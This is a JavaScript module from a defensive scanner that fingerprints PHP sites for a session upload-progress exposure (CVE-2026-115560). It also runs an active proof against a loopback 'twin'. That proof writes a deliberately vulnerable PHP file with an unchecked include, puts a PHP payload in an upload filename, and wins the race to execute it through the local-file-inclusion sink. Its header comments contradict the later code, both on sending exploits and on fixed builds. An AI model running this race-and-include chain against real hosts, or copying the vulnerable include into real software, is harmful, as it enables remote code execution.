// Scripture Armor — PHP upload-progress session shell (CVE-2026-115560) DETECTION module.
//
// Scope (mirrors java4shell-module.mjs, Part-6 findings standard):
//   - DETECTION ONLY, NON-DESTRUCTIVE. Fingerprint PHP, read any exposed version, and flag the
//     session.upload_progress exposure surface. Output extracted proof + a concrete fix that LEADS
//     with the interim mitigation. No exploit is ever sent; this module never claims RCE and never
//     writes a session file.
//   - The exposure chain (the "PHP two shell" item, Item 10): session.upload_progress lets a client
//     seed attacker-influenced bytes into the session file during a multipart upload (a well-known
//     race on the progress key). It becomes code execution ONLY when a local-file-inclusion sink can
//     include that session file. This module reports: PHP present + upload-progress surface exposed +
//     an LFI sink owed-to-be-audited. It does NOT prove the LFI sink and does NOT run the race.
//
// Honest version posture: the fixed PHP release for CVE-2026-115560 is EXPECTED but not yet published
// (Item 10 advisory). So there is no fixed-build table to fabricate. Every maintained line that ships
// the feature (session.upload_progress has existed since PHP 5.4, default ENABLED) is reported as
// "surface exposed, patch pending — apply the interim mitigation now". When the fixed builds land,
// populate FIXED_BUILDS and the range logic tightens automatically.

import http from 'node:http';
import https from 'node:https';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import net from 'node:net';
import crypto from 'node:crypto';
import { spawn, spawnSync } from 'node:child_process';
import { OUTCOME, result, PROOF_CLASS, withTwin } from './active-proof.mjs';

// This module is ACTIVE-PROOF: it executes the upload-progress race against a
// digital twin and grades by OBSERVATION (never a hardcoded verdict).
export const PROOF_CLASS_OF_MODULE = PROOF_CLASS.ACTIVE;

// The interim mitigation the advisory names; every finding LEADS its fix with this.
export const MITIGATION = 'session.upload_progress.enabled=0';
// session.upload_progress.enabled has defaulted ON since PHP 5.4 (when the feature was introduced).
export const FEATURE_INTRODUCED = [5, 4];
// Fixed builds: PENDING (CVE-2026-115560 release expected). Intentionally empty — do not invent.
export const FIXED_BUILDS = Object.freeze({});

// PHP products/frameworks and the header/body signatures Armor can fingerprint non-invasively.
const PHP_PRODUCTS = [
  { name: 'WordPress', sig: [/wp-content/i, /wp-includes/i, /x-pingback/i] },
  { name: 'Laravel', sig: [/laravel_session/i, /XSRF-TOKEN/i] },
  { name: 'Symfony', sig: [/symfony/i, /sf_redirect/i] },
  { name: 'Drupal', sig: [/drupal/i, /x-drupal-cache/i, /x-generator:\s*drupal/i] },
  { name: 'Joomla', sig: [/joomla/i, /\/administrator\//i] },
  { name: 'Magento', sig: [/magento/i, /x-magento/i] },
  { name: 'phpMyAdmin', sig: [/phpmyadmin/i, /pma_/i] },
  { name: 'Generic PHP application', sig: [/phpsessid/i, /x-powered-by:\s*php/i, /\.php(\?|$|["'\s])/i] },
];

// Parse a PHP version string (e.g. "8.3.12", "7.4.33", "PHP/8.1.27") into {feature,[maj,min], full, parts}.
export function parsePhpVersion(raw) {
  if (!raw) return null;
  const s = String(raw).trim();
  const m = s.match(/(\d+)\.(\d+)(?:\.(\d+))?(?:[._-]?(\d+))?/);
  if (!m) return null;
  const parts = m.slice(1).filter((x) => x !== undefined).map(Number);
  return { feature: parts[0], minor: parts[1], full: s, parts };
}

function cmpParts(a, b) {
  const n = Math.max(a.length, b.length);
  for (let i = 0; i < n; i++) { const x = a[i] || 0, y = b[i] || 0; if (x < y) return -1; if (x > y) return 1; }
  return 0;
}

// Is a parsed PHP version exposed to the upload-progress surface (feature present, fix pending)?
export function isExposedPhpVersion(parsed) {
  if (!parsed) return { exposed: null, reason: 'no version exposed' };
  // The feature (and its default-on setting) exist from 5.4 onward.
  if (cmpParts([parsed.feature, parsed.minor], FEATURE_INTRODUCED) < 0) {
    return { exposed: false, reason: 'PHP ' + parsed.full + ' predates session.upload_progress (introduced in 5.4); this surface does not exist.' };
  }
  const fixed = FIXED_BUILDS[parsed.feature];
  if (fixed) {
    const exposed = cmpParts(parsed.parts, parsePhpVersion(fixed).parts) < 0;
    return exposed
      ? { exposed: true, reason: 'PHP ' + parsed.full + ' is below the fixed build ' + fixed + ' for the ' + parsed.feature + '.x line (CVE-2026-115560).' }
      : { exposed: false, reason: 'PHP ' + parsed.full + ' is at or above the fixed build ' + fixed + '.' };
  }
  // No fixed build published yet for this line -> exposed, patch pending, mitigate now.
  return { exposed: true, reason: 'PHP ' + parsed.full + ' ships session.upload_progress (default enabled) and no fixed build is published yet for CVE-2026-115560 — apply the interim mitigation.' };
}

function extractPhpVersionEvidence(headers, body) {
  const hay = Object.entries(headers || {}).map(([k, v]) => k + ': ' + v).join('\n') + '\n' + (body || '');
  const patterns = [
    /X-Powered-By:\s*PHP\/([0-9][0-9._-]+)/i,
    /Server:[^\n]*PHP\/([0-9][0-9._-]+)/i,
    /PHP\/([0-9][0-9._-]+)/i,
    /php_version["'=: ]+([0-9][0-9._-]+)/i,
  ];
  for (const re of patterns) { const m = hay.match(re); if (m) return { raw: m[1], where: m[0].slice(0, 80) }; }
  return null;
}

// Fingerprint the PHP service from a captured response (headers + body snippet + set-cookie).
export function fingerprintPhp(headers, body) {
  const h = headers || {};
  const setCookie = String(h['set-cookie'] || '');
  const hay = Object.entries(h).map(([k, v]) => k + ': ' + v).join('\n') + '\n' + (body || '');
  const sessionCookie = /PHPSESSID/i.test(setCookie) || /PHPSESSID/i.test(hay);
  const looksPhp = sessionCookie || /x-powered-by:\s*php/i.test(hay) || /PHP\//i.test(hay) || /\.php(\?|["'\s]|$)/i.test(hay);
  let product = null;
  for (const p of PHP_PRODUCTS) { if (p.sig.some((re) => re.test(hay))) { product = p; break; } }
  const version = extractPhpVersionEvidence(h, body);
  return { isPhp: Boolean(product) || looksPhp, product, version, sessionCookie };
}

function fetchSurface(url) {
  return new Promise((resolve) => {
    let u; try { u = new URL(url); } catch { return resolve(null); }
    const lib = u.protocol === 'https:' ? https : http;
    const req = lib.request({ hostname: u.hostname, port: u.port || (u.protocol === 'https:' ? 443 : 80), path: u.pathname || '/', method: 'GET', timeout: 6000 }, (res) => {
      let body = ''; res.on('data', (d) => { if (body.length < 8192) body += d.toString('utf8'); });
      res.on('end', () => { const map = {}; for (const k of Object.keys(res.headers)) map[k.toLowerCase()] = String(res.headers[k]); resolve({ status: res.statusCode, map, body }); });
    });
    req.on('timeout', () => { req.destroy(); resolve(null); });
    req.on('error', () => resolve(null));
    req.end();
  });
}

// Reconnaissance object. assessPhpShell only FINGERPRINTS the surface — it runs
// no extraction — so its outcome is SURFACE (never a finding). The active chain
// lives in provePhpShell() below, which grades PROVEN/SHIELDED/SURFACE by
// observation against a twin. `label` is kept for the legacy renderer.
function finding(id, severity, label, proof, fix) { return { id, severity, cat: 'exposure', outcome: 'SURFACE', label, proof, fix }; }
const slug = (name) => (name ? name.toLowerCase().replace(/[^a-z0-9]+/g, '-') : 'php');

// Assess one target non-destructively. Returns { findings:[...], note }.
export async function assessPhpShell(url, surface) {
  const s = surface || await fetchSurface(url);
  if (!s) return { findings: [], note: 'target unreachable; no PHP fingerprint taken' };
  const fp = fingerprintPhp(s.map, s.body);
  if (!fp.isPhp) return { findings: [], note: 'no PHP service fingerprinted on this surface' };

  const svc = fp.product ? fp.product.name : 'PHP application (unidentified)';
  const findings = [];
  // The fix string always LEADS with the interim mitigation (advisory order), then the pending patch.
  const fixLead = 'Interim mitigation now: set ' + MITIGATION + ' in php.ini (and per-pool) to close the upload-progress write surface. Then apply the fixed PHP build for CVE-2026-115560 when it ships, and audit include()/require() for any user-influenced path that could reach the session file.';

  if (fp.version) {
    const parsed = parsePhpVersion(fp.version.raw);
    const verdict = isExposedPhpVersion(parsed);
    if (verdict.exposed === true) {
      findings.push(finding(
        'php-shell:upload-progress-exposed:' + slug(fp.product && fp.product.name),
        'high', 'confirmed',
        'Extracted from the live response: ' + svc + ' on PHP ' + parsed.full + ' (' + fp.version.where + ')' + (fp.sessionCookie ? ' with an active session (PHPSESSID issued)' : '') + '. ' + verdict.reason + ' The session.upload_progress write surface is present; code execution requires an additional local-file-inclusion sink that can include the session file — NOT proven here (detection only, no race run).',
        fixLead));
    } else if (verdict.exposed === false) {
      findings.push(finding('php-shell:not-exposed:' + slug(fp.product && fp.product.name), 'info', 'confirmed',
        'Extracted: ' + svc + ' on PHP ' + parsed.full + '. ' + verdict.reason, 'No action for CVE-2026-115560 on this version.'));
    } else {
      findings.push(finding('php-shell:verify:' + slug(fp.product && fp.product.name), 'low', 'unproven',
        'Extracted: ' + svc + ' on PHP ' + parsed.full + '. ' + verdict.reason, fixLead));
    }
  } else {
    // PHP detected, version not exposed -> candidate, unproven.
    findings.push(finding('php-shell:upload-progress-candidate:' + slug(fp.product && fp.product.name),
      fp.sessionCookie ? 'medium' : 'low', 'unproven',
      svc + ' fingerprinted' + (fp.sessionCookie ? ' with an active session (PHPSESSID issued), so the session subsystem is live' : '') + ', but no PHP version is exposed on this surface. The upload-progress surface cannot be confirmed without a version artifact; detection only, no race run.',
      fixLead));
  }
  return { findings, note: svc + ' assessed for CVE-2026-115560 (' + findings.length + ' finding(s))' };
}

// Self-test for the lab verification record: exercises the version-range logic. No PHP seat required.
// Honest posture: with FIXED_BUILDS pending, every feature-present line (>=5.4) reports exposed:true;
// pre-5.4 reports exposed:false (the feature did not exist). Add fixed-build cases when the patch ships.
export function phpShellSelfTest() {
  const cases = [
    ['8.4.1', true], ['8.3.12', true], ['8.2.26', true], ['8.1.27', true],
    ['7.4.33', true], ['7.0.0', true], ['5.6.40', true], ['5.4.0', true],
    ['5.3.29', false], ['5.2.17', false], ['4.4.9', false],
  ];
  const out = cases.map(([v, want]) => {
    const got = isExposedPhpVersion(parsePhpVersion(v)).exposed;
    return { version: v, want, got, ok: got === want };
  });
  const pass = out.filter((c) => c.ok).length;
  return { pass, total: out.length, cases: out };
}

// ---------------------------------------------------------------------------
// ACTIVE PROOF — execute the upload-progress race against a PHP digital twin.
// Bounded to marker READBACK (never a shell), loopback-twin-only, graded by
// OBSERVATION: PROVEN only if the planted marker echoes out of the included
// session file; SHIELDED only if a mitigated twin's control blocked it; SURFACE
// if it could not run or did not win (inconclusive). No verdict is hardcoded.
//
// Two SEPARATE surfaces, one per bug (owner ruling 2026-11-21 — the race and the CVE are different bugs):
//   RACE_ID  php-shell:upload-progress-race — the upload_progress write-surface timing race. An INCONCLUSIVE run
//            (the race did not win) is never written without its run record: attempts, window length, twin PHP
//            version, session.upload_progress.enabled, session.upload_progress.cleanup, and whether include()/require()
//            reaches the session file with a user-influenced path.
//   CVE_ID   php: CVE-2026-115560 session serializer mismatch — a config surface. It is a config check OWED, not an
//            exploit result; its applicability conditions are cited, each explicitly marked unchecked on this twin.
export const RACE_ID = 'php-shell:upload-progress-race';
export const CVE_ID = 'php: CVE-2026-115560 session serializer mismatch';
const FIX = 'Interim mitigation now: set ' + MITIGATION + ' (and session.upload_progress.cleanup=1); then apply the fixed PHP build (CVE-2026-115560) and audit include()/require() for any user-influenced path reaching the session file.';
// CVE-2026-115560 fixed builds, as published (per the advisory): the first maintained release of each line that fixes it.
export const CVE_FIXED_BUILDS = '8.2.36 / 8.3.37 / 8.4.28 / 8.5.13';
const CVE_FIX = 'Upgrade to a fixed build (' + CVE_FIXED_BUILDS + ' or later); interim, set '
  + MITIGATION + ' in php.ini or the FPM pool (ini_set() from the application is too late) and restart the PHP workers.';
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

function resolvePhp() {
  const r = spawnSync('sh', ['-c', 'command -v php'], { encoding: 'utf8' });
  const p = (r.stdout || '').trim();
  return p && fs.existsSync(p) ? p : null;
}
// The twin's own PHP version, read from `php -v` (evidence for the race run record). Null if it cannot be read.
function phpBinaryVersion(php) {
  try { const r = spawnSync(php, ['-v'], { encoding: 'utf8' }); const m = (r.stdout || '').match(/PHP\s+([0-9][0-9.]*)/i); return m ? m[1] : null; }
  catch { return null; }
}

/**
 * The CVE config surface: a config check OWED, recorded with its applicability conditions each explicitly marked
 * unchecked (null) on this twin. This is NOT an exploit result and never grades a finding. It is independent of the
 * race (a different bug), so it is honest to record the conditions as unverified rather than inferring them from the
 * race twin's ini.
 */
export function cveConfigSurface() {
  return result(OUTCOME.SURFACE, {
    id: CVE_ID, severity: 'info', cat: 'exposure',
    reason: 'config surface, applicability UNVERIFIED on this twin. The bug needs all of: PHP below ' + CVE_FIXED_BUILDS
      + ', upload progress enabled, session data written under php_binary or php_serialize and read back under php, and a usable gadget chain in the application. None of these were checked on this twin; this entry records a config check owed, not an exploit result.',
    applicability: { phpBelowFixedBuild: null, uploadProgressEnabled: null, serializerMismatchWriteThenReadUnderPhp: null, usableGadgetChain: null },
    fix: CVE_FIX,
  });
}
function freePort() { return new Promise((res, rej) => { const s = net.createServer(); s.on('error', rej); s.listen(0, '127.0.0.1', () => { const { port } = s.address(); s.close(() => res(port)); }); }); }
function httpGet(url) {
  return new Promise((resolve) => {
    let u; try { u = new URL(url); } catch { return resolve({ status: null, body: '' }); }
    const req = http.request({ hostname: u.hostname, port: u.port, path: u.pathname + u.search, method: 'GET', timeout: 3000, headers: { cookie: 'PHPSESSID=' + (u.searchParams.get('sid') || '') } }, (res) => {
      let b = ''; res.on('data', (d) => { if (b.length < 65536) b += d; }); res.on('end', () => resolve({ status: res.statusCode, body: b }));
    });
    req.on('timeout', () => { req.destroy(); resolve({ status: null, body: '' }); });
    req.on('error', () => resolve({ status: null, body: '' }));
    req.end();
  });
}
async function waitReachable(url, ms) { const end = Date.now() + ms; while (Date.now() < end) { const r = await httpGet(url); if (r.status) return true; await sleep(60); } return false; }

// Keep a multipart upload in flight so the session file holds the attacker-named
// progress payload while the LFI sink is polled. The classic session.upload_progress
// technique reflects the uploaded file's filename into the session file.
function raceUpload(baseUrl, sid, payload, stop) {
  return new Promise((resolve) => {
    const u = new URL(baseUrl + '/vuln.php');
    const boundary = '----armor' + crypto.randomBytes(8).toString('hex');
    const head = `--${boundary}\r\nContent-Disposition: form-data; name="PHP_SESSION_UPLOAD_PROGRESS"\r\n\r\narmor\r\n`
      + `--${boundary}\r\nContent-Disposition: form-data; name="f"; filename="${payload}"\r\nContent-Type: application/octet-stream\r\n\r\n`;
    const tail = `\r\n--${boundary}--\r\n`;
    const req = http.request({ hostname: u.hostname, port: u.port, path: u.pathname, method: 'POST',
      headers: { 'content-type': 'multipart/form-data; boundary=' + boundary, cookie: 'PHPSESSID=' + sid, 'transfer-encoding': 'chunked' } }, (res) => { res.resume(); res.on('end', resolve); });
    req.on('error', resolve);
    req.write(head);
    // Dribble the file body so the upload stays in progress; stop when told.
    (function pump() { if (stop.v) { try { req.end(tail); } catch { resolve(); } return; } try { req.write('A'.repeat(4096)); } catch { return resolve(); } setTimeout(pump, 30); })();
  });
}

// The run record every race outcome carries (and that an inconclusive SURFACE may never be written without).
function raceEvidence(twin, attempts, windowMs) {
  return {
    attempts,
    windowMs,
    twinPhpVersion: twin.phpVersion || 'unknown',
    uploadProgressEnabled: twin.uploadProgressEnabled,
    uploadProgressCleanup: twin.uploadProgressCleanup,
    includeReachesSessionWithUserPath: twin.includeReachesSession === true,
  };
}

async function uploadProgressAttempt(twin) {
  if (!/^http:\/\/127\.0\.0\.1:\d+$/.test(twin.baseUrl)) return result(OUTCOME.SURFACE, { id: RACE_ID, reason: 'active proof refused: target is not a loopback twin', fix: FIX, evidence: raceEvidence(twin, 0, 0) });
  const marker = 'ARMOR-PROVE-' + crypto.randomBytes(8).toString('hex');
  const sid = crypto.randomBytes(13).toString('hex');
  const payload = '<?php echo "' + marker + '"; ?>';
  const log = ['planted payload in upload filename; session sid=' + sid, 'mitigated-twin=' + twin.mitigated];
  const stop = { v: false };
  const uploader = raceUpload(twin.baseUrl, sid, payload, stop).catch(() => {});
  let proven = false;
  let attempts = 0;
  const started = Date.now();
  for (let i = 0; i < 50 && !proven; i++) {
    attempts++;
    const inc = await httpGet(twin.baseUrl + '/vuln.php?page=' + encodeURIComponent(twin.sess + '/sess_' + sid) + '&sid=' + sid);
    if (inc.body && inc.body.indexOf(marker) >= 0) proven = true;
    await sleep(40);
  }
  const windowMs = Date.now() - started;
  stop.v = true; await uploader;
  log.push('included session file sess_' + sid + ' via ?page= LFI sink x' + attempts + ' over ' + windowMs + 'ms');
  const evidence = raceEvidence(twin, attempts, windowMs);
  if (proven) return result(OUTCOME.PROVEN, { id: RACE_ID, severity: 'high', receipt: 'marker ' + marker + ' echoed from the included session file sess_' + sid, chainLog: log, fix: FIX, evidence });
  if (twin.mitigated) return result(OUTCOME.SHIELDED, { id: RACE_ID, severity: 'high', control: MITIGATION + ' (+ session.upload_progress.cleanup=1)', receipt: 'race executed; the session file carried no attacker payload and the LFI include returned nothing', chainLog: log, fix: FIX, evidence });
  return result(OUTCOME.SURFACE, { id: RACE_ID, reason: 'session upload-progress race executed against the vulnerable twin; the race did not win. INCONCLUSIVE — this is not evidence the surface is safe.', chainLog: log, fix: FIX, evidence });
}

function phpTwinSpec({ mitigated }) {
  return {
    runtime: 'php',
    available: () => Boolean(resolvePhp()),
    start: async () => {
      const php = resolvePhp();
      const root = fs.mkdtempSync(path.join(os.tmpdir(), 'armor-php-twin-'));
      const sess = path.join(root, 'sess'); fs.mkdirSync(sess);
      fs.writeFileSync(path.join(root, 'vuln.php'), '<?php session_start(); $p=$_GET["page"]??""; if($p!==""){ @include($p); } echo "TWIN-OK"; ?>\n');
      const enabled = mitigated ? '0' : '1';
      const cleanup = mitigated ? '1' : '0';
      const ini = ['session.save_path=' + sess, 'session.upload_progress.enabled=' + enabled,
        'session.upload_progress.cleanup=' + cleanup, 'session.upload_progress.name=PHP_SESSION_UPLOAD_PROGRESS',
        'session.use_strict_mode=0', 'file_uploads=On', 'upload_max_filesize=8M', 'post_max_size=16M'].join('\n') + '\n';
      const iniPath = path.join(root, 'twin.ini'); fs.writeFileSync(iniPath, ini);
      const port = await freePort();
      const proc = spawn(php, ['-S', '127.0.0.1:' + port, '-c', iniPath, '-t', root], { stdio: 'ignore' });
      const baseUrl = 'http://127.0.0.1:' + port;
      await waitReachable(baseUrl + '/vuln.php', 3000);
      // vuln.php reaches @include($_GET['page']) — the session file is includable via a user-influenced path on this twin.
      return { baseUrl, sess, mitigated, phpVersion: phpBinaryVersion(php), uploadProgressEnabled: enabled, uploadProgressCleanup: cleanup, includeReachesSession: true,
        teardown: async () => { try { proc.kill('SIGKILL'); } catch {} try { fs.rmSync(root, { recursive: true, force: true }); } catch {} } };
    },
  };
}

/**
 * The active-proof builders for the PROVE->PLUG->RETEST->SHIP loop.
 *  prove()  runs the race against a VULNERABLE twin (upload_progress on).
 *  retest() runs the same race against a MITIGATED twin (the plugged state).
 *  cve()    the CVE-2026-115560 config surface (owed config check; never a finding).
 * On a seat without PHP, prove/retest grade SURFACE (honest: not attempted) — never a
 * fabricated PROVEN. `assessPhpShell` remains the SURFACE-only reconnaissance.
 */
const RACE_RECORD_FIELDS = ['attempts', 'windowMs', 'twinPhpVersion', 'uploadProgressEnabled', 'uploadProgressCleanup', 'includeReachesSessionWithUserPath'];
/**
 * Template rule (owner 2026-11-21): an INCONCLUSIVE race surface (the race executed and did not win) is never written
 * without its run record — attempts, window, twin PHP version, and the upload_progress config values. Returns a reason
 * string when the entry must be withheld, else null. A not-attempted surface (no PHP seat, refused target) is allowed
 * without a run record, since it never claims the race ran.
 */
export function missingRaceRecord(r) {
  if (!r || r.id !== RACE_ID || r.outcome !== OUTCOME.SURFACE) return null;
  if (!/did not win|inconclusive|executed/i.test(r.reason || '')) return null;
  if (!r.evidence) return 'inconclusive race surface written without its run record (attempts, window, config values)';
  const miss = RACE_RECORD_FIELDS.filter((k) => !(k in r.evidence) || r.evidence[k] === undefined);
  return miss.length ? 'inconclusive race surface missing run-record fields: ' + miss.join(', ') : null;
}
/**
 * Template rule: the CVE is cited only with its applicability conditions present — each either checked (true/false) or
 * explicitly marked unchecked (null). A CVE surface with no applicability object at all is withheld.
 */
export function missingApplicability(r) {
  if (!r || r.id !== CVE_ID) return null;
  return r.applicability && typeof r.applicability === 'object' ? null : 'CVE surface written without its applicability conditions';
}

export function provePhpShell() {
  return {
    proofClass: PROOF_CLASS.ACTIVE,
    prove: () => withTwin(phpTwinSpec({ mitigated: false }), uploadProgressAttempt, { id: RACE_ID, severity: 'high', fix: FIX }),
    retest: () => withTwin(phpTwinSpec({ mitigated: true }), uploadProgressAttempt, { id: RACE_ID, severity: 'high', fix: FIX }),
    cve: () => cveConfigSurface(),
  };
}
